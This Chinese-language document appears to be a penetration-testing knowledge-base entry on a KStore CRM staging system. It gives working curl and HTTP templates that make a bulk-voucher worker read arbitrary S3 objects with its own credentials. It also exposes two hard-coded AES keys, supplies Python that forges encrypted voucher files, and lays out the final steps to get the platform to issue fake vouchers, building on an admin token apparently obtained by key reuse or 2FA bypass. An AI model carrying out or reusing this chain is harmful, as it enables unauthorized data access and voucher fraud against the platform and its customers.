# KStore CRM 批量发券作业：fileUrl 不校验预签名 + worker 以自身凭据 GetObject + 前端硬编码 AES 批量券密钥

## 0. 一句话结论

`POST /v1/jobs/enqueue`（`jobType=VOUCHER_BULK_UPLOAD`）把客户端提交的 `fileUrl` 交给后台 worker 用**平台自身的 AWS SDK 凭据**去 `GetObject`。worker 只做「host → bucket、path(+query) → object」的朴素切分，**既不解析也不校验 URL 里的预签名参数**。因此：

1. 任意已认证用户都能让 worker 以其服务端身份读取该角色可达的任意 S3 对象（实测公开桶读到内容并进入解密阶段，私有桶回 `404 NoSuchKey` 而不是 `403`，说明确有对象级读权限）；
2. 结合前端 chunk 中硬编码的 AES-128-CBC 批量券密钥，具备自造 base64 密文券 CSV 驱动平台发卡的完整条件（最后一环未执行，见 §7）。

## 1. 与库内相邻条目的区别（先看，别重复）

- **kb#27101**（eXlr8 jobs b2bReports S3 匿名 GetObject）是**匿名直读公共桶**，取数请求零凭据；本条是**作业队列驱动的服务端读取**：凭据在 worker 侧，读的是「worker 能读而攻击者不能读」的对象（私有桶同样命中），机制与影响面都不同。
- **kb#1303 / kb#27340** 是同一目标获卡链的 negative 结论（cart/orders 全局 Bearer 死锁、b2c confirm 乐观回显），本条绕开了订单链，从**内部发券作业面**切入，可作为互补而非重复。

## 2. 前置条件

1. 一枚可调用 CRM `/v1/*` 的 Bearer。本例为 stage 上游签发的 `SUPER_ADMIN` JWT（role=SUPER_ADMIN，cpId/dpId 为 `*`；来源见 kb#27196 JWT 密钥复用 / kb#1383 弱口令+2FA TOFU）。**普通租户管理员是否也能入队未验证，别默认**。
2. 请求头 `storeId: <store-slug>`（slug 形式，例 `kstore-global`；数字 id 会 404）。
3. `fileUrl` 必须是**绝对 URL**（含 scheme + host），裸 key 会被入队层拒绝（见 §5-C）。
4. 必须直连：`curl --noproxy '*'`，或 python `http.client`/`requests(trust_env=False)` + 关闭 SSL 校验。本机 mitmproxy 会改写响应、造成全阴性假结论。
5. 作业为异步：`enqueue` 只返回 `jobId`，真实结果要另发 `GET /v1/jobs/{jobId}` 读 `status` 与 `details.error`。

## 3. 请求模板

```bash
H=https://stage-platform-kstore-crm.kstore.global
TOK='<SUPER_ADMIN_BEARER>'
SID='kstore-global'                 # 必须是 store slug
C=(-H "Authorization: Bearer $TOK" -H "storeId: $SID" -H 'Content-Type: application/json')

# 入队
curl -sS --noproxy '*' -X POST "$H/v1/jobs/enqueue" "${C[@]}" -d '{
  "fileUrl":"https://<public-bucket>.s3.<region>.amazonaws.com/<path>/<key>.csv",
  "jobType":"VOUCHER_BULK_UPLOAD",
  "uploadedBy":"<SUPER_ADMIN_EMAIL>"
}'
# → 200 {"jobId":"<uuid>","message":"Job successfully enqueued","enqueuedAt":"..."}

# 读结果（唯一判据来源）
curl -sS --noproxy '*' "$H/v1/jobs/<uuid>" -H "Authorization: Bearer $TOK" -H "storeId: $SID"
```

## 4. 证据 A：公开桶无签名 URL —— 读取成功，失败在解密

```http
POST /v1/jobs/enqueue HTTP/1.1
Host: stage-platform-kstore-crm.kstore.global
Authorization: Bearer <SUPER_ADMIN_BEARER>
storeId: kstore-global
Content-Type: application/json

{"fileUrl":"https://stage-platform-exlr8-public.s3.ap-south-1.amazonaws.com/b2bReports/SALES_REPORT/_20261109_to_20261109.csv","jobType":"VOUCHER_BULK_UPLOAD","uploadedBy":"<SUPER_ADMIN_EMAIL>"}
```

```http
HTTP/1.1 200 OK
{"jobId":"0d25be3f-f4f3-431a-a174-53f9aa84a444","message":"Job successfully enqueued","enqueuedAt":"2026-11-10T23:54:23Z"}
```

```http
GET /v1/jobs/0d25be3f-f4f3-431a-a174-53f9aa84a444  → 200
job.status = FAILED
job.details.error = "failed to decrypt voucher bulk upload data: failed to decode cipherText: illegal base64 data at input byte 0"
```

**判据**：错误发生在 **decrypt** 阶段而不是 `create S3 reader` / `GetObject` 阶段 ⇒ 对象已被 worker 成功读到并送入解密器。这是「服务端确实代读了该 URL」的第一条硬证据。

## 5. 证据 B/C/D：签名不校验、必须绝对 URL、私有桶也走自身凭据

### B. 同一 URL 追加伪造 AWS4 签名 query → 整条 query 进 object key

```http
POST /v1/jobs/enqueue  body.fileUrl =
https://stage-platform-exlr8-public.s3.ap-south-1.amazonaws.com/b2bReports/SALES_REPORT/_20261109_to_20261109.csv
  ?X-Amz-Algorithm=AWS4-HMAC-SHA256
  &X-Amz-Credential=FAKE%2F20261110%2Fap-south-1%2Fs3%2Faws4_request
  &X-Amz-Date=20261110T000000Z&X-Amz-Expires=300
  &X-Amz-SignedHeaders=host&X-Amz-Signature=000…0
```

```http
→ 200 {"jobId":"55615d6d-ccc1-4313-8348-730de880482f", ...}

GET /v1/jobs/55615d6d-… → job.status=FAILED
job.details.error =
"failed to create S3 reader (bucket=stage-platform-exlr8-public,
 object=b2bReports/SALES_REPORT/_20261109_to_20261109.csv?X-Amz-Algorithm=…&X-Amz-Signature=000…):
 operation error S3: GetObject … StatusCode: 404 … NoSuchKey"
```

**判据（关键）**：报错里的 `object=` **原样包含整条 query string**。这说明 worker 的切分逻辑是 `path+query` 全部当作 object key，**根本没有把 `X-Amz-*` 当作签名参数去校验或回放**；所谓「预签名 URL」在这里只是字符串装饰。若存在签名校验，伪造签名应回 `403 SignatureDoesNotMatch`，而不是 `404 NoSuchKey`。

### C. 裸路径 → 入队层拒绝

```http
body.fileUrl = "b2bReports/SALES_REPORT/_20261109_to_20261109.csv"
```

```http
→ 500  "failed to enqueue job: Code: 400 … Invalid request"
```

**判据**：入队层强制绝对 URL。裸 key 不可用，不是漏洞不存在。

### D. 私有桶同 key → 404 NoSuchKey（不是 403）

```http
body.fileUrl = https://stage-platform-exlr8-private.s3.ap-south-1.amazonaws.com/b2bReports/SALES_REPORT/_20261109_to_20261109.csv
```

```http
→ 200 {"jobId":"d27198a9-1277-478d-b826-552da5b545bc", ...}

GET /v1/jobs/d27198a9-… → FAILED
"failed to create S3 reader (bucket=stage-platform-exlr8-private,
 object=b2bReports/SALES_REPORT/_20261109_to_20261109.csv): … StatusCode: 404 … NoSuchKey"
```

**判据（关键）**：私有桶对匿名者是 `403 AccessDenied`；这里回 `404 NoSuchKey`，说明请求是**以 worker 的 IAM 身份**发出的、该身份对桶有读权限，只是 key 不存在。⇒ **worker 用自己的凭据 GetObject 成立**，影响面不止「公开桶本来就公开」。
> 附带更正历史结论 #71905「worker 对 fileUrl 恒 403」：那是桶特定现象，不是通用行为。

## 6. 证据 E：批量券数据的 AES-128-CBC 密钥硬编码在前端 chunk

静态文件 `/root/artex/data/tasks/189/i41841/js/4eeefa8c51e31058.js` 明文片段：

```js
let a=r.default.enc.Utf8.parse("TecHtreEiTSYsteM");
…
r.default.AES.decrypt(_?.toString(), a,
  {keySize:16, iv:a, mode:r.default.mode.CBC, padding:r.default.pad.Pkcs7})
…
AES.encrypt(…)
```

结论：**AES-128-CBC，key = IV = `TecHtreEiTSYsteM`（16 字节 ASCII），PKCS7 填充，密文再 base64**。与证据 A 的 `failed to decode cipherText: illegal base64 data at input byte 0` 完全吻合（服务端期望 base64 密文）。

> 同一构建里另一个 chunk `6a4d97660b88a75e.js` 存在同形状 helper 但使用另一常量 `A9fKp2ZQmX7W1eRt` —— 说明该前端有两套加密 helper，实战中两个密钥都要试。

自造密文的参考实现（本轮**未执行**，仅给出最小代码）：

```python
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
import base64
key = b"TecHtreEiTSYsteM"
ct  = AES.new(key, AES.MODE_CBC, iv=key).encrypt(pad(csv_bytes, 16))
open("vouchers.b64", "wb").write(base64.b64encode(ct))
```

## 7. 唯一未执行的决定性实验（下一步先做这个）

前置已全部具备（kb fact 71908 已证 `/v1/file-upload/upload` 可指定任意 `objectName` 且落在 worker 可读的公开桶）。闭环只差三发：

1. 用 `TecHtreEiTSYsteM` 对 5 行自造券 CSV（按平台模板列：券码/面额/批次等，列名以真实批量模板为准）做 AES-128-CBC(key=IV, PKCS7) → base64；
2. `PUT /v1/file-upload/upload`（或等效上传面）投到 worker 可读桶，取**不带签名**的对象 URL；
3. 以该 URL 入队 `VOUCHER_BULK_UPLOAD`，轮询 `GET /v1/jobs/{jobId}`。

**成功判据**：`job.status == COMPLETED` 且 `details.successfulRows > 0`（或随后能读到券入库/发券记录）。只有走到这一步才算「可伪造发券」闭环；本轮**未完成**。

## 8. 判据表

| 观测 | 含义 |
|---|---|
| enqueue → 200 且返回 jobId | 作业入口接受客户端 `fileUrl`，无来源白名单 |
| job.error 在 `failed to decode cipherText` / decrypt 阶段 | **S3 读取已成功**（核心阳性） |
| job.error 在 `failed to create S3 reader` 且 `object=` 含整条 `?X-Amz-…` | worker 不解析签名参数，**签名校验不存在** |
| 私有桶回 `404 NoSuchKey` 而非 `403 AccessDenied` | worker 以**自身凭据**发起 GetObject，具备桶读权限 |
| 裸 key → 入队 500 `Invalid request` | 只接受绝对 URL，不是阴性 |
| 前端 chunk 出现 `AES.decrypt(..., {keySize:16, iv:a, mode:CBC, padding:Pkcs7})` 且 key 为明文常量 | 批量券信封可离线复现（key=IV） |

## 9. 边界（别夸大）

已证实：

- 已认证用户可让 worker 读取其可达的任意 S3 对象（公开桶读到内容进入解密；私有桶证明以自身身份发出 GetObject）；
- `fileUrl` 的预签名参数不参与任何校验；
- 批量券密文格式（base64 + AES-128-CBC/key=IV/PKCS7）与密钥可从公开前端取得。

**未证实**：

- 未证明能读取「任意第三方私有对象」（只验证了 key 存在时的读权限形态，未遍历他人租户对象）；
- **未完成**「合法密文 CSV → 作业 COMPLETED → 券入库/发券」的最终闭环，因此不写成「已可发卡」；
- 未验证 prod 环境同路径；本条为 stage。

## 10. 失败时的常见原因

1. **走了本机 mitmproxy** → 响应被改写或直接 502/000。必须 `--noproxy '*'` / `trust_env=False`。
2. **storeId 用了数字 id** → 404；必须是 store slug。
3. **fileUrl 用相对 key** → 入队 500 `Invalid request`；必须绝对 URL（且 host 要能被映射到目标桶）。
4. **只发 enqueue 不看 job 详情** → 入队 200 只代表受理，必须 `GET /v1/jobs/{jobId}` 读 `details.error` 才能定性。
5. **把 `403` 当结论** → 先区分 `403 AccessDenied`（无权限）与 `404 NoSuchKey`（有权限但 key 不存在）；两者对「worker 是否用自身凭据」意义完全相反。
6. **prod/stage 混用** → 桶名与环境要配对，跨环境必然 NoSuchKey。
7. **Bearer 过期** → JWT TTL 约 3600s，每轮前重取（含 TOTP 重签），否则 401 会被误判为接口关闭。
8. **密钥只用了一个** → 该构建存在两套 helper（`TecHtreEiTSYsteM` / `A9fKp2ZQmX7W1eRt`），解密失败先换另一个。